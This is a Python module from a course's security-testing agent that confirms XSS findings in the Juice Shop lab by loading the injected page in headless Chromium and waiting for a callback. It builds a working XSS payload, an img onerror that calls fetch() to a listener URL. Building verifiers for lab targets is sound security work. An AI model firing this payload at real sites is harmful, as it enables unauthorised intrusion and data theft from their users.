"""
Headless-browser XSS verifier for the Software Security (CNC 418) agent.
SRS M04-02 ("confirming XSS execution via headless-browser callbacks").

A reflected/stored string is only proof of XSS if a real browser EXECUTES it.
We load the page in headless Chromium (Playwright) with a payload that calls
fetch() back to our OOB listener. If the token reaches the listener, the script
truly ran in the DOM, so the finding is verified. Otherwise it is discarded.

Playwright is optional to import so the rest of the test-suite runs without a
browser installed; verify_xss raises a clear message if it is missing.
"""

from agent.verifier import VerifyResult


def xss_payload(callback_url: str) -> str:
    """A context-light payload that proves execution by calling home.

    Juice Shop reflects the search term into the DOM with innerHTML. A plain
    <script> element inserted that way never runs, so we use an <img> whose
    onerror handler fires as soon as the broken image is parsed.
    """
    return f'<img src=x onerror=\'fetch("{callback_url}")\'>'


def verify_xss(target_url: str, listener, inject, timeout: float = 8.0) -> VerifyResult:
    """
    target_url : a lab URL (checked by the caller's ScopedClient scope rules)
    listener   : an OOBListener
    inject     : callable(payload:str) -> str; returns the full URL that reflects
                 the payload (so this works for query, path or fragment sinks)
    """
    try:
        from playwright.sync_api import sync_playwright
    except ImportError as exc:  # pragma: no cover
        raise RuntimeError(
            "Playwright is needed for XSS verification. Install it with:\n"
            "  pip install playwright\n  playwright install chromium"
        ) from exc

    token = listener.new_token()
    url = inject(xss_payload(listener.callback_url(token)))

    with sync_playwright() as p:
        browser = p.chromium.launch(headless=True)
        page = browser.new_page()
        try:
            page.goto(url, wait_until="networkidle", timeout=timeout * 1000)
        except Exception:
            pass  # a slow/partial load is fine; the callback is what matters
        executed = listener.wait_for(token, timeout=timeout)
        browser.close()

    return VerifyResult(
        verified=executed,
        method="headless_browser_callback",
        evidence=(f"Injected script executed in headless Chromium and called back with "
                  f"token {token}." if executed
                  else "No callback received; the browser did not execute the payload."),
        details={"token": token, "url": url},
    )
